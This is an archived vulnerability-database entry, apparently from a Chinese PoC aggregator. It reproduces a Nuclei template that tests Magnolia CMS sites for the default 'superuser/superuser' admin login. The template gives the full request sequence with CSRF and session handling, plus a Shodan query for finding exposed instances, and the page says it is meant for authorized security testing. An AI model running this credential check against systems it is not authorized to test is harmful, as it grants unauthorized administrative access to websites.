---
title: 'magnolia-default-login: Magnolia CMS Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: magnolia-cms
product: Magnolia CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/magnolia-default-login.yaml
biupoc_url: https://poc.biu.life/ti/VE4rh6AfLZ6SPfRqN1TggBawYeEgxdMAHxCqdKObU-yipIxRjKmMyfoiYplEfIT20WRkyEM1yNtaNy-l-jhBiQ8EJMom5g
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/magnolia-default-login.yaml
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/magnolia-default-login.yaml
- https://docs.magnolia-cms.com/product-docs/Authoring/Logging-in/
- https://docs.magnolia-cms.com/product-docs/6.2/Administration/Security/Default-roles-groups-and-users/
---

# magnolia-default-login: Magnolia CMS Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VE4rh6AfLZ6SPfRqN1TggBawYeEgxdMAHxCqdKObU-yipIxRjKmMyfoiYplEfIT20WRkyEM1yNtaNy-l-jhBiQ8EJMom5g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Magnolia CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Magnolia CMS default login credentials were detected.

## PoC

```yaml
id: magnolia-default-login

info:
  name: Magnolia CMS Default Login - Detect
  author: pussycat0x
  severity: high
  description: Magnolia CMS default login credentials were detected.
  reference:
    - https://www.magnolia-cms.com/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
    cpe: cpe:2.3:a:magnolia-cms:magnolia_cms:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: html:"Magnolia is a registered trademark"
    product: magnolia_cms
    vendor: magnolia-cms
  tags: magnolia,default-login,vuln

http:
  - raw:
      - |
        GET /.magnolia/admincentral HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /.magnolia/admincentral HTTP/1.1
        Host: {{Hostname}}
        Cookie: csrf={{csrf}};JSESSIONID={{session}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/.magnolia/admincentral

        mgnlUserId={{username}}&mgnlUserPSWD={{password}}&csrf={{csrf}}
      - |
        GET /.magnolia/admincentral/PUSH?v-uiId=1 HTTP/1.1
        Host: {{Hostname}}
        Cookie: csrf={{csrf}}; JSESSIONID={{session}}

    payloads:
      username:
        - superuser
      password:
        - superuser
    attack: pitchfork

    extractors:
      - type: kval
        name: csrf
        part: header
        internal: true
        kval:
          - csrf

      - type: kval
        name: session
        internal: true
        part: header
        kval:
          - JSESSIONID

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - '"changes":'
          - '"resources":'
        condition: and

      - type: word
        part: header_3
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022013df67d718d844657a1308b61a42a76152ecbc8092c3497fbf8386c429d72969022100f4303a9f26012d3c24535df2a3038b3e546e1fab57f2411e8e4276ec77905c41:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_magnolia-default-login-magnolia-cms-default-login-detect.yaml`](../../pocs/2025/2025_magnolia-default-login-magnolia-cms-default-login-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/magnolia-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/magnolia-default-login.yaml
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/magnolia-default-login.yaml
- https://docs.magnolia-cms.com/product-docs/Authoring/Logging-in/
- https://docs.magnolia-cms.com/product-docs/6.2/Administration/Security/Default-roles-groups-and-users/
